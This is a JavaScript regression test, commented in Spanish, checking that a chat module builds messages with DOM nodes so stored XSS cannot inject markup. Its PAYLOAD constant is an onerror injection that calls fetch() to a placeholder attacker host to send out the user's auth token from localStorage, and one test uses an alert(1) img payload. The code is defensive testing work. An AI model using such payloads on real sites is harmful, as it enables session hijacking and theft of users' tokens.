/**
 * Regresión del XSS almacenado en el chat (chat.js).
 * Ejecutar con: node --test src/test/js/*.test.js
 * Los mensajes se construyen con nodos del DOM (nunca con innerHTML), así que el contenido
 * recibido del servidor no puede inyectar atributos ni etiquetas.
 */
const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const JS_DIR = path.join(__dirname, '../../main/resources/static/js');

function fakeElement(tagName) {
    return {
        tagName: tagName.toUpperCase(),
        className: '',
        src: '',
        alt: '',
        textContent: '',
        children: [],
        appendChild(child) { this.children.push(child); return child; }
    };
}

function loadChat() {
    const context = {
        console,
        setTimeout,
        clearTimeout,
        AbortController,
        window: { location: { hash: '#/chat' } },
        localStorage: { getItem: () => null, setItem() {}, removeItem() {} },
        document: {
            getElementById: () => null,
            createElement: fakeElement,
            createTextNode: text => ({ nodeType: 3, textContent: String(text) })
        },
        App: { currentUser: { id: 1 }, renderNavbar() {} }
    };
    vm.createContext(context);
    const source = ['firebase-config.js', 'chat.js']
        .map(f => fs.readFileSync(path.join(JS_DIR, f), 'utf8'))
        .join('\n;\n');
    return vm.runInContext(source + '\n;({ Chat })', context);
}

const PNG_B64 = 'iVBORw0KGgoAAAAN';
const PAYLOAD = `x" onerror="fetch('https://atacante/?t='+localStorage.unimatch_token)`;

test('una imagen válida se muestra con un <img> cuyo src es un data URL del formato real', () => {
    const { Chat } = loadChat();
    const el = Chat.messageElement({ remitenteId: 1, tipo: 'imagen', imagenBase64: PNG_B64, fecha: null }, 1);

    assert.equal(el.className, 'message sent');
    const img = el.children[0];
    assert.equal(img.tagName, 'IMG');
    assert.equal(img.src, 'data:image/png;base64,' + PNG_B64);
});

test('una imagen con marcado inyectado no genera <img> ni atributos', () => {
    const { Chat } = loadChat();
    const el = Chat.messageElement({ remitenteId: 2, tipo: 'imagen', imagenBase64: PAYLOAD, fecha: null }, 1);

    assert.equal(el.className, 'message received');
    assert.ok(el.children.every(c => c.tagName !== 'IMG'));
    assert.equal(el.children[0].textContent, 'Imagen no disponible');
});

test('el texto del mensaje se inserta como nodo de texto, sin interpretar HTML', () => {
    const { Chat } = loadChat();
    const html = '<img src=x onerror="alert(1)">';
    const el = Chat.messageElement({ remitenteId: 2, tipo: 'texto', contenido: html, fecha: null }, 1);

    assert.equal(el.children[0].nodeType, 3);
    assert.equal(el.children[0].textContent, html);
});
